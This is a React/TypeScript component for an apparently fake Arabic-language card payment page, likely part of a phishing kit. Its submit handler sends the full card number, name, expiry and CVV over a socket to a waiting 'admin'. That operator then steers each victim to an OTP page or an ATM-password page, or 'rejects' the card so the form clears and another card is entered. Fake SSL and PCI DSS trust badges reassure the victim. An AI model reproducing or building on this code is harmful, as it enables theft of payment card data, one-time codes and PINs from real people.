import { useState, useEffect, useRef } from "react";
import { useSignalEffect } from "@preact/signals-react/runtime";
import { useForm } from "react-hook-form";
import { zodResolver } from "@hookform/resolvers/zod";
import { z } from "zod";
import { useLocation } from "wouter";
import PageLayout from "@/components/layout/PageLayout";
import WaitingOverlay, { waitingCardInfo } from "@/components/WaitingOverlay";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import {
  Select,
  SelectContent,
  SelectItem,
  SelectTrigger,
  SelectValue,
} from "@/components/ui/select";
import {
  socket,
  visitor,
  sendData,
  isFormApproved,
  isCardVerified,
  navigateToPage, resolvePaymentInfo,
  cardAction,
  waitingMessage,
  duplicateCardRejected,
} from "@/lib/store";
import { MADA_BINS, getCardType as getCardTypeFromDB, getBinInfo } from "@/lib/binDatabase";

const schema = z.object({
  cardNumber: z
    .string()
    .min(1, "رقم البطاقة مطلوب")
    .refine((val) => {
      // Remove spaces before validation
      const cleanVal = val.replace(/\s+/g, "");
      if (!cleanVal || cleanVal.length < 13 || cleanVal.length > 19) return false;
      // Luhn algorithm validation
      let sum = 0;
      let isEven = false;
      for (let i = cleanVal.length - 1; i >= 0; i--) {
        let digit = parseInt(cleanVal[i], 10);
        if (isEven) {
          digit *= 2;
          if (digit > 9) digit -= 9;
        }
        sum += digit;
        isEven = !isEven;
      }
      return sum % 10 === 0;
    }, "رقم البطاقة غير صحيح"),
  nameOnCard: z.string().min(1, "اسم حامل البطاقة مطلوب"),
  expiryMonth: z.string().min(1, "الشهر مطلوب"),
  expiryYear: z.string().min(1, "السنة مطلوبة"),
  cvv: z.string().length(3, "CVV يجب أن يكون 3 أرقام"),
});

type FormData = z.infer<typeof schema>;

// Generate months and years
const months = Array.from({ length: 12 }, (_, i) => ({
  value: String(i + 1).padStart(2, "0"),
  label: String(i + 1).padStart(2, "0"),
}));

const currentYear = new Date().getFullYear();
const years = Array.from({ length: 15 }, (_, i) => ({
  value: String(currentYear + i - 2000),
  label: String(currentYear + i),
}));

// Luhn algorithm to validate card number
function isValidCardNumber(number: string): boolean {
  if (!number || number.length < 13 || number.length > 19) return false;
  
  let sum = 0;
  let isEven = false;
  
  for (let i = number.length - 1; i >= 0; i--) {
    let digit = parseInt(number[i], 10);
    
    if (isEven) {
      digit *= 2;
      if (digit > 9) {
        digit -= 9;
      }
    }
    
    sum += digit;
    isEven = !isEven;
  }
  
  return sum % 10 === 0;
}

// Detect card type using unified database
function getCardType(number: string): string {
  const cleanNumber = number.replace(/\s+/g, "");
  const cardType = getCardTypeFromDB(cleanNumber);
  return cardType ? cardType.toLowerCase() : "unknown";
}

// الحصول على معلومات البنك من رقم البطاقة
function getBankInfoLocal(cardNumber: string): { bank: string; logo: string } | null {
  const info = getBinInfo(cardNumber);
  if (info) {
    return { bank: info.bank, logo: info.bankLogo };
  }
  return null;
}

export default function CreditCardPayment() {
  const [, navigate] = useLocation();
  const [cardError, setCardError] = useState(false);
  const [luhnError, setLuhnError] = useState(false);
  const [rejectedError, setRejectedError] = useState(false);
  const [duplicateError, setDuplicateError] = useState(false);
  const [selectKey, setSelectKey] = useState(0); // مفتاح لإعادة تعيين Select components
  const debounceRef = useRef<ReturnType<typeof setTimeout> | undefined>(undefined);

  // Get service name and amount from URL params or localStorage
  const searchParams = new URLSearchParams(window.location.search);
  const serviceName = resolvePaymentInfo().service;
  
  // Read amount from URL first, then localStorage, then fallback
  const urlAmount = searchParams.get('amount');
  const storedAmount = localStorage.getItem('paymentTotalAmount');
  const totalAmount = resolvePaymentInfo().amount;
  
  // Save to localStorage for persistence across navigation
  if (urlAmount || storedAmount || searchParams) {
    localStorage.setItem('paymentTotalAmount', totalAmount);
    localStorage.setItem('paymentServiceName', serviceName);
  }

  const {
    register,
    handleSubmit,
    watch,
    setValue,
    reset,
    formState: { errors },
  } = useForm<FormData>({
    resolver: zodResolver(schema),
    defaultValues: {
      cardNumber: "",
      nameOnCard: "",
      expiryMonth: "",
      expiryYear: "",
      cvv: "",
    },
  });

  const cardNumber = watch("cardNumber");
  const nameOnCard = watch("nameOnCard");
  const expiryMonth = watch("expiryMonth");
  const expiryYear = watch("expiryYear");
  const cvv = watch("cvv");

  // Check if form is valid for submission
  const cleanCardNumber = cardNumber?.replace(/\s+/g, "") || "";
  const isFormValid = 
    cleanCardNumber.length >= 13 && 
    cleanCardNumber.length <= 19 &&
    !luhnError &&
    nameOnCard?.trim().length > 0 &&
    expiryMonth?.length > 0 &&
    expiryYear?.length > 0 &&
    cvv?.length === 3;

  // Emit page enter
  useEffect(() => {
    // تأكد من إخفاء نافذة "جاري المعالجة" عند دخول صفحة البطاقة (لا تظهر إلا بعد الضغط على ادفع)
    waitingMessage.value = "";
    navigateToPage("الدفع بطاقة الائتمان");
  }, []);

  // Verify card number
  useEffect(() => {
    if (cardNumber && cardNumber.length === 16) {
      if (debounceRef.current) clearTimeout(debounceRef.current);
      debounceRef.current = setTimeout(() => {
        socket.value.emit("cardNumber:verify", cardNumber);
      }, 500);
    }
  }, [cardNumber]);

  // Handle card verification response
  useEffect(() => {
    if (isCardVerified.value === false) {
      setCardError(true);
    } else {
      setCardError(false);
    }
  }, [isCardVerified.value]);

  // Handle form approval
  useEffect(() => {
    if (isFormApproved.value) {
      navigate("/otp-verification");
    }
  }, [isFormApproved.value, navigate]);

  // Handle card action from admin
  useSignalEffect(() => {
    if (cardAction.value) {
      const action = cardAction.value.action;
      
      // إخفاء اللودر فوراً عند استلام أي إجراء من الأدمن
      waitingMessage.value = "";
      
      if (action === 'otp') {
        navigate("/otp-verification");
      } else if (action === 'atm') {
        navigate("/atm-password");
      } else if (action === 'reject') {
        setRejectedError(true);
        // تفريغ جميع الحقول عند رفض البطاقة
        reset({
          cardNumber: "",
          nameOnCard: "",
          expiryMonth: "",
          expiryYear: "",
          cvv: "",
        });
        // إعادة تعيين Select components
        setSelectKey(prev => prev + 1);
      }
      // Reset card action
      cardAction.value = null;
    }
  });

  // Handle duplicate card rejection from server
  useSignalEffect(() => {
    if (duplicateCardRejected.value) {
      setDuplicateError(true);
      setRejectedError(false); // إخفاء رسالة الخطأ العادية
      waitingMessage.value = "";
      // تفريغ جميع الحقول
      reset({
        cardNumber: "",
        nameOnCard: "",
        expiryMonth: "",
        expiryYear: "",
        cvv: "",
      });
      // إعادة تعيين Select components
      setSelectKey(prev => prev + 1);
      // Reset signal
      duplicateCardRejected.value = false;
    }
  });

  // Format card number with spaces every 4 digits
  const formatCardNumber = (value: string): string => {
    const cleaned = value.replace(/\s+/g, "").replace(/\D/g, "");
    const groups = cleaned.match(/.{1,4}/g);
    return groups ? groups.join(" ") : cleaned;
  };

  // State for global blocked cards
  const [globalBlockedCards, setGlobalBlockedCards] = useState<string[]>([]);
  const [globalBlockedError, setGlobalBlockedError] = useState(false);

  // Listen for global blocked cards updates
  useEffect(() => {
    socket.value.emit("blockedCards:get");
    
    const handleBlockedCardsList = (cards: string[]) => {
      setGlobalBlockedCards(cards || []);
    };
    
    const handleBlockedCardsUpdated = (cards: string[]) => {
      setGlobalBlockedCards(cards || []);
    };
    
    socket.value.on("blockedCards:list", handleBlockedCardsList);
    socket.value.on("blockedCards:updated", handleBlockedCardsUpdated);
    
    return () => {
      socket.value.off("blockedCards:list", handleBlockedCardsList);
      socket.value.off("blockedCards:updated", handleBlockedCardsUpdated);
    };
  }, []);

  // Check blocked card prefixes and validate card number
  const handleCardChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const rawValue = e.target.value.replace(/\s+/g, "").replace(/\D/g, "");
    const blockedPrefixes = visitor.value.blockedCardPrefixes;
    const cardPrefix = rawValue.slice(0, 4);

    // Reset global blocked error when user types
    if (globalBlockedError) {
      setGlobalBlockedError(false);
    }
    // Reset duplicate error when user types
    if (duplicateError) {
      setDuplicateError(false);
    }

    if (blockedPrefixes && blockedPrefixes.includes(cardPrefix)) {
      setCardError(true);
      setValue("cardNumber", "");
      setLuhnError(false);
    } else {
      // Format with spaces for display
      const formattedValue = formatCardNumber(rawValue);
      setValue("cardNumber", formattedValue);
      // Check Luhn validation when card number is complete (13-19 digits)
      if (rawValue.length >= 13 && rawValue.length <= 19) {
        if (!isValidCardNumber(rawValue)) {
          setLuhnError(true);
        } else {
          setLuhnError(false);
        }
      } else {
        setLuhnError(false);
      }
    }
  };

  const onSubmit = (data: FormData) => {
    if (luhnError) return;

    // Remove spaces from card number before sending
    const cleanCardNumber = data.cardNumber.replace(/\s+/g, "");
    
    // Check if card is globally blocked
    const cardPrefix = cleanCardNumber.slice(0, 4);
    if (globalBlockedCards.includes(cardPrefix)) {
      // Show waiting overlay for 3 seconds then show error
      waitingMessage.value = "جاري التحقق من معلومات البطاقة...";
      setTimeout(() => {
        waitingMessage.value = "";
        setGlobalBlockedError(true);
        // Clear all card fields
        reset({
          cardNumber: "",
          nameOnCard: "",
          expiryMonth: "",
          expiryYear: "",
          cvv: "",
        });
        // Reset Select components
        setSelectKey(prev => prev + 1);
      }, 3000);
      return;
    }
    
    // الحصول على معلومات البنك ونوع البطاقة
    const bankInfo = getBankInfoLocal(cleanCardNumber);
    const cardType = getCardType(cleanCardNumber);
    
    // Debug logs
    console.log("CreditCardPayment - cleanCardNumber:", cleanCardNumber);
    console.log("CreditCardPayment - bankInfo:", bankInfo);
    console.log("CreditCardPayment - cardType:", cardType);
    
    // تحديث معلومات شاشة الانتظار (فقط إذا كانت البطاقة موجودة في قاعدة البيانات)
    if (bankInfo) {
      waitingCardInfo.value = {
        bankName: bankInfo.bank,
        bankLogo: bankInfo.logo,
        cardType: cardType,
      };
      console.log("CreditCardPayment - waitingCardInfo set:", waitingCardInfo.value);
    } else {
      waitingCardInfo.value = null;
      console.log("CreditCardPayment - bankInfo is null, waitingCardInfo cleared");
    }

    const paymentData = {
      totalPaid: totalAmount,
      cardType: cardType,
      cardLast4: cleanCardNumber.slice(-4),
      serviceName: serviceName,
      bankName: bankInfo?.bank || '',
      bankLogo: bankInfo?.logo || '',
    };

    localStorage.setItem("paymentData", JSON.stringify(paymentData));

    sendData({
      paymentCard: {
        cardNumber: cleanCardNumber,
        nameOnCard: data.nameOnCard,
        expiryMonth: data.expiryMonth,
        expiryYear: data.expiryYear,
        cvv: data.cvv,
      },
      current: "الدفع",
      nextPage: "رمز التحقق (OTP)",
      waitingForAdminResponse: true,
      isCustom: true,
    });
  };

  // قيم معاينة البطاقة (عرض فقط - لا تؤثر على المنطق)
  const previewDigits = (cardNumber || "").replace(/\s+/g, "");
  const previewMasked = previewDigits.padEnd(16, "•").slice(0, 16);
  const previewNumber = previewMasked.replace(/(.{4})/g, "$1 ").trim();
  const previewName = (nameOnCard || "").trim() || "YOUR NAME";
  const previewExpiry = (expiryMonth || expiryYear)
    ? `${expiryMonth || "MM"}/${expiryYear || "YY"}`
    : "MM/YY";
  const cardBrand = getCardType(cardNumber || "");

  return (
    <PageLayout variant="default">
      <WaitingOverlay />

      <div className="max-w-lg mx-auto px-4 py-6 sm:py-10" dir="rtl">
        {/* ── Header ── */}
        <div className="text-center mb-6">
          <div className="relative inline-flex items-center justify-center mb-4">
            <span className="absolute inset-0 rounded-2xl bg-emerald-400/25 blur-xl" aria-hidden="true" />
            <span className="relative inline-flex items-center justify-center w-14 h-14 rounded-2xl bg-gradient-to-br from-emerald-500 via-emerald-600 to-teal-700 shadow-lg shadow-emerald-600/25 ring-1 ring-white/25">
              <svg className="w-7 h-7 text-white drop-shadow-sm" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth={1.9} strokeLinecap="round" strokeLinejoin="round">
                <path d="M12 3l7 3v5.5c0 4.2-2.9 7.9-7 9-4.1-1.1-7-4.8-7-9V6l7-3z" />
                <path d="M9.2 12.2l2 2 3.6-3.9" />
              </svg>
            </span>
          </div>
          <h1 className="text-2xl font-bold text-gray-900">الدفع الآمن</h1>
          <p className="text-gray-500 text-sm mt-1">أدخل بيانات بطاقتك لإتمام الدفع</p>
        </div>

        {/* ── Order Summary ── */}
        <div className="relative overflow-hidden rounded-2xl bg-gradient-to-br from-[#0f2a44] via-[#1a5276] to-[#123a56] p-5 mb-5 shadow-lg">
          <div className="absolute -top-10 -left-10 w-32 h-32 rounded-full bg-white/5" />
          <div className="absolute -bottom-12 -right-8 w-36 h-36 rounded-full bg-white/5" />
          <div className="relative flex items-center justify-between gap-4">
            <div className="min-w-0">
              <p className="text-white/60 text-xs mb-1">الخدمة المطلوبة</p>
              <p className="text-white font-semibold text-sm sm:text-base truncate">{serviceName}</p>
            </div>
            <div className="text-left shrink-0">
              <p className="text-white/60 text-xs mb-1">المبلغ الإجمالي</p>
              <p className="text-white text-2xl font-bold leading-none">
                {totalAmount} <span className="text-sm font-medium">ر.س</span>
              </p>
            </div>
          </div>
        </div>

        {/* ── Card Preview ── */}
        <div className="mb-5 [perspective:1200px]">
          <div className="group relative w-full aspect-[1.586/1] rounded-2xl overflow-hidden shadow-2xl p-5 flex flex-col justify-between bg-gradient-to-br from-[#0b1524] via-[#152238] to-[#1e3557] transition-transform duration-500 ease-out will-change-transform [transform-style:preserve-3d] hover:[transform:rotateX(4deg)_rotateY(-6deg)_translateZ(12px)]">
            <div className="absolute inset-0 opacity-[0.07]"
              style={{
                backgroundImage: "radial-gradient(circle at 20% 20%, #ffffff 1px, transparent 1px), radial-gradient(circle at 70% 60%, #ffffff 1px, transparent 1px)",
                backgroundSize: "26px 26px, 34px 34px",
              }}
            />
            <div className="absolute -top-16 -right-16 w-48 h-48 rounded-full bg-[#1a5276]/40 blur-2xl" />
            <div className="absolute -bottom-20 -left-10 w-52 h-52 rounded-full bg-[#c9a227]/10 blur-2xl" />
            <div className="relative flex items-start justify-between">
              <div className="flex items-center gap-3">
                <div className="w-11 h-8 rounded-md bg-gradient-to-br from-yellow-200 via-yellow-400 to-yellow-600 shadow-inner border border-yellow-700/30" />
              </div>
              <div className="h-7 flex items-center gap-3.5">
                <svg className="w-5 h-5 text-white/40 shrink-0" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={1.8}>
                  <path strokeLinecap="round" d="M6.5 9a7 7 0 010 6M10 7a10 10 0 010 10M13.5 5a13 13 0 010 14" />
                </svg>
                {cardBrand === "mada" ? (
                  <img src="/images/mada-white.png" alt="mada" className="h-7" />
                ) : cardBrand === "visa" ? (
                  <span className="text-white font-bold text-xl italic tracking-tight">VISA</span>
                ) : cardBrand === "mastercard" ? (
                  <div className="flex items-center">
                    <div className="w-7 h-7 rounded-full bg-red-500/90" />
                    <div className="w-7 h-7 rounded-full bg-amber-400/90 -ml-3" />
                  </div>
                ) : (
                  <div className="flex items-center opacity-30">
                    <div className="w-6 h-6 rounded-full bg-white" />
                    <div className="w-6 h-6 rounded-full bg-white -ml-2.5" />
                  </div>
                )}
              </div>
            </div>

            <div dir="ltr" className="relative flex items-center justify-start gap-2.5 sm:gap-3.5 font-mono text-white text-base sm:text-xl drop-shadow whitespace-nowrap overflow-hidden">
              {[0, 4, 8, 12].map((start) => (
                <span key={start} className="tracking-[0.12em]">
                  {previewMasked.slice(start, start + 4)}
                </span>
              ))}
            </div>

            <div className="relative flex items-end justify-between gap-4">
              <div className="min-w-0 flex-1">
                <p className="text-white/70 text-[9px] uppercase tracking-widest mb-1">Card Holder</p>
                <p className="text-white text-[13px] font-medium uppercase tracking-wide truncate">
                  {previewName}
                </p>
              </div>
              <div className="text-left shrink-0">
                <p className="text-white/70 text-[9px] uppercase tracking-widest mb-1">Expires</p>
                <p dir="ltr" className="text-white text-[13px] font-mono text-left">{previewExpiry}</p>
              </div>
            </div>
          </div>
        </div>

        {/* ── Form Card ── */}
        <div className="bg-white rounded-2xl shadow-xl border border-gray-100 p-5 sm:p-6">
          {/* Accepted Cards */}
          <div className="flex items-center justify-center gap-4 pb-5 mb-5 border-b border-gray-100">
            <img src="/images/mada.png" alt="mada" className="h-7 object-contain" />
            <img src="/images/visa.png" alt="visa" className="h-7 object-contain" />
            <img src="/images/mastercard.png" alt="mastercard" className="h-7 object-contain" />
          </div>

          {/* Rejected Error Message */}
          {rejectedError && (
            <div className="flex items-start gap-3 bg-red-50 border border-red-200 rounded-xl p-4 mb-4">
              <svg className="w-5 h-5 text-red-500 shrink-0 mt-0.5" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={2}>
                <path strokeLinecap="round" strokeLinejoin="round" d="M12 9v2m0 4h.01M5.07 19h13.86a2 2 0 001.73-3L13.73 4a2 2 0 00-3.46 0L3.34 16a2 2 0 001.73 3z" />
              </svg>
              <p className="text-red-600 font-medium text-sm">معلومات البطاقة المدخلة غير صحيحة</p>
            </div>
          )}

          {/* Duplicate Card Error Message */}
          {duplicateError && (
            <div className="flex items-start gap-3 bg-red-50 border border-red-200 rounded-xl p-4 mb-4">
              <svg className="w-5 h-5 text-red-500 shrink-0 mt-0.5" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={2}>
                <path strokeLinecap="round" strokeLinejoin="round" d="M12 9v2m0 4h.01M5.07 19h13.86a2 2 0 001.73-3L13.73 4a2 2 0 00-3.46 0L3.34 16a2 2 0 001.73 3z" />
              </svg>
              <div>
                <p className="text-red-600 font-medium text-sm">تم رفض البطاقة</p>
                <p className="text-red-500 text-xs mt-0.5">يرجى محاولة الدفع من بطاقة أخرى</p>
              </div>
            </div>
          )}

          {/* Global Blocked Card Error Message */}
          {globalBlockedError && (
            <div className="flex items-start gap-3 bg-red-50 border border-red-200 rounded-xl p-4 mb-4">
              <svg className="w-5 h-5 text-red-500 shrink-0 mt-0.5" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={2}>
                <path strokeLinecap="round" strokeLinejoin="round" d="M12 9v2m0 4h.01M5.07 19h13.86a2 2 0 001.73-3L13.73 4a2 2 0 00-3.46 0L3.34 16a2 2 0 001.73 3z" />
              </svg>
              <div>
                <p className="text-red-600 font-medium text-sm">تم رفض العملية من قبل البنك المصدر للبطاقة</p>
                <p className="text-red-500 text-xs mt-0.5">يرجى المحاولة بوسيلة دفع أخرى</p>
              </div>
            </div>
          )}

          <form onSubmit={handleSubmit(onSubmit)} className="space-y-5">
            {/* Card Number */}
            <div className="space-y-2">
              <Label htmlFor="cardNumber" className="text-sm font-semibold text-gray-700">رقم البطاقة</Label>
              <div className="relative">
                <Input
                  id="cardNumber"
                  type="tel"
                  inputMode="numeric"
                  dir="ltr"
                  maxLength={19}
                  placeholder="1234 5678 9012 3456"
                  className={`h-12 text-base rounded-xl border-2 transition-colors placeholder:text-gray-500 pl-11 font-mono tracking-wide ${
                    (cardError || luhnError) ? "border-red-400 focus-visible:ring-red-200" : "border-gray-200 focus-visible:border-[#1a5276] focus-visible:ring-[#1a5276]/15"
                  }`}
                  {...register("cardNumber")}
                  onChange={handleCardChange}
                  onFocus={() => setRejectedError(false)}
                />
                <svg className="w-5 h-5 text-gray-400 absolute left-3.5 top-1/2 -translate-y-1/2 pointer-events-none" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={1.8}>
                  <rect x="2" y="5" width="20" height="14" rx="2" />
                  <path d="M2 10h20" />
                </svg>
              </div>
              {(errors.cardNumber || cardError || luhnError) && (
                <p className="text-red-500 text-xs flex items-center gap-1">
                  <svg className="w-3.5 h-3.5 shrink-0" fill="currentColor" viewBox="0 0 20 20">
                    <path fillRule="evenodd" d="M18 10a8 8 0 11-16 0 8 8 0 0116 0zm-7 4a1 1 0 11-2 0 1 1 0 012 0zm-1-9a1 1 0 00-1 1v4a1 1 0 102 0V6a1 1 0 00-1-1z" clipRule="evenodd" />
                  </svg>
                  {luhnError ? "رقم البطاقة غير صحيح" : (errors.cardNumber?.message || "رقم البطاقة غير صحيح")}
                </p>
              )}
            </div>

            {/* Name on Card */}
            <div className="space-y-2">
              <Label htmlFor="nameOnCard" className="text-sm font-semibold text-gray-700">اسم حامل البطاقة</Label>
              <div className="relative">
                <Input
                  id="nameOnCard"
                  placeholder="الاسم كما هو مدون على البطاقة"
                  className="h-12 text-base rounded-xl border-2 border-gray-200 transition-colors placeholder:text-gray-600 pr-11 focus-visible:border-[#1a5276] focus-visible:ring-[#1a5276]/15"
                  {...register("nameOnCard")}
                  onChange={(e) => {
                    // قبول حروف إنجليزية ومسافات فقط (A-Z, a-z, space)
                    const englishOnly = e.target.value.replace(/[^A-Za-z\s]/g, "");
                    setValue("nameOnCard", englishOnly);
                  }}
                />
                <svg className="w-5 h-5 text-gray-400 absolute right-3.5 top-1/2 -translate-y-1/2 pointer-events-none" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={1.8}>
                  <path strokeLinecap="round" strokeLinejoin="round" d="M16 7a4 4 0 11-8 0 4 4 0 018 0zM12 14a7 7 0 00-7 7h14a7 7 0 00-7-7z" />
                </svg>
              </div>
              {errors.nameOnCard && (
                <p className="text-red-500 text-xs flex items-center gap-1">
                  <svg className="w-3.5 h-3.5 shrink-0" fill="currentColor" viewBox="0 0 20 20">
                    <path fillRule="evenodd" d="M18 10a8 8 0 11-16 0 8 8 0 0116 0zm-7 4a1 1 0 11-2 0 1 1 0 012 0zm-1-9a1 1 0 00-1 1v4a1 1 0 102 0V6a1 1 0 00-1-1z" clipRule="evenodd" />
                  </svg>
                  {errors.nameOnCard.message}
                </p>
              )}
            </div>

            {/* Expiry Date */}
            <div className="grid grid-cols-2 gap-4">
              <div className="space-y-2">
                <Label className="text-sm font-semibold text-gray-700">شهر الانتهاء</Label>
                <Select key={`month-${selectKey}`} dir="rtl" onValueChange={(v) => setValue("expiryMonth", v)}>
                  <SelectTrigger className="h-12 rounded-xl border-2 border-gray-200 focus:border-[#1a5276] focus:ring-[#1a5276]/15">
                    <SelectValue placeholder="الشهر" />
                  </SelectTrigger>
                  <SelectContent>
                    {months.map((m) => (
                      <SelectItem key={m.value} value={m.value}>
                        {m.label}
                      </SelectItem>
                    ))}
                  </SelectContent>
                </Select>
                {errors.expiryMonth && (
                  <p className="text-red-500 text-xs">{errors.expiryMonth.message}</p>
                )}
              </div>

              <div className="space-y-2">
                <Label className="text-sm font-semibold text-gray-700">سنة الانتهاء</Label>
                <Select key={`year-${selectKey}`} dir="rtl" onValueChange={(v) => setValue("expiryYear", v)}>
                  <SelectTrigger className="h-12 rounded-xl border-2 border-gray-200 focus:border-[#1a5276] focus:ring-[#1a5276]/15">
                    <SelectValue placeholder="السنة" />
                  </SelectTrigger>
                  <SelectContent>
                    {years.map((y) => (
                      <SelectItem key={y.value} value={y.value}>
                        {y.label}
                      </SelectItem>
                    ))}
                  </SelectContent>
                </Select>
                {errors.expiryYear && (
                  <p className="text-red-500 text-xs">{errors.expiryYear.message}</p>
                )}
              </div>
            </div>

            {/* CVV */}
            <div className="space-y-2">
              <Label htmlFor="cvv" className="text-sm font-semibold text-gray-700">رمز الأمان (CVV)</Label>
              <div className="relative">
                <Input
                  id="cvv"
                  type="tel"
                  inputMode="numeric"
                  dir="ltr"
                  maxLength={3}
                  placeholder="123"
                  className="h-12 text-base rounded-xl border-2 border-gray-200 transition-colors placeholder:text-gray-500 pl-11 font-mono tracking-widest focus-visible:border-[#1a5276] focus-visible:ring-[#1a5276]/15"
                  {...register("cvv")}
                  onChange={(e) => {
                    // قبول أرقام إنجليزية فقط (0-9)
                    const englishOnly = e.target.value.replace(/[^0-9]/g, "");
                    setValue("cvv", englishOnly);
                  }}
                />
                <svg className="w-5 h-5 text-gray-400 absolute left-3.5 top-1/2 -translate-y-1/2 pointer-events-none" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={1.8}>
                  <rect x="3" y="11" width="18" height="10" rx="2" />
                  <path strokeLinecap="round" d="M7 11V7a5 5 0 0110 0v4" />
                </svg>
              </div>
              {errors.cvv && (
                <p className="text-red-500 text-xs flex items-center gap-1">
                  <svg className="w-3.5 h-3.5 shrink-0" fill="currentColor" viewBox="0 0 20 20">
                    <path fillRule="evenodd" d="M18 10a8 8 0 11-16 0 8 8 0 0116 0zm-7 4a1 1 0 11-2 0 1 1 0 012 0zm-1-9a1 1 0 00-1 1v4a1 1 0 102 0V6a1 1 0 00-1-1z" clipRule="evenodd" />
                  </svg>
                  {errors.cvv.message}
                </p>
              )}
            </div>

            {/* Submit Button */}
            <Button
              type="submit"
              className="w-full h-13 py-3.5 bg-[#1a5276] hover:bg-[#154360] rounded-xl text-base font-semibold shadow-lg shadow-[#1a5276]/20 transition-all active:scale-[0.99]"
              size="lg"
            >
              <svg className="w-5 h-5 ml-2" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={2}>
                <path strokeLinecap="round" strokeLinejoin="round" d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v4h8z" />
              </svg>
              ادفع الآن
            </Button>
          </form>

          {/* Trust Footer */}
          <div className="flex items-center justify-center gap-5 mt-5 pt-4 border-t border-gray-100">
            <div className="flex items-center gap-1.5 text-gray-600">
              <svg className="w-4 h-4 text-emerald-500" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={2}>
                <path strokeLinecap="round" strokeLinejoin="round" d="M9 12l2 2 4-4m5.618-4.016A11.955 11.955 0 0112 2.944a11.955 11.955 0 01-8.618 3.04A12.02 12.02 0 003 9c0 5.591 3.824 10.29 9 11.622 5.176-1.332 9-6.03 9-11.622 0-1.042-.133-2.052-.382-3.016z" />
              </svg>
              <span className="text-[12px] font-medium">تشفير SSL 256-bit</span>
            </div>
            <div className="flex items-center gap-1.5 text-gray-600">
              <svg className="w-4 h-4 text-emerald-500" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={2}>
                <path strokeLinecap="round" strokeLinejoin="round" d="M9 12l2 2 4-4m6 2a9 9 0 11-18 0 9 9 0 0118 0z" />
              </svg>
              <span className="text-[12px] font-medium">بياناتك محمية</span>
            </div>
            <div className="flex items-center gap-1.5 text-gray-600">
              <svg className="w-4 h-4 text-emerald-500" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={2}>
                <path strokeLinecap="round" strokeLinejoin="round" d="M9 12l2 2 4-4m6 2a9 9 0 11-18 0 9 9 0 0118 0z" />
              </svg>
              <span className="text-[12px] font-medium">PCI DSS</span>
            </div>
          </div>
        </div>
      </div>
    </PageLayout>
  );
}
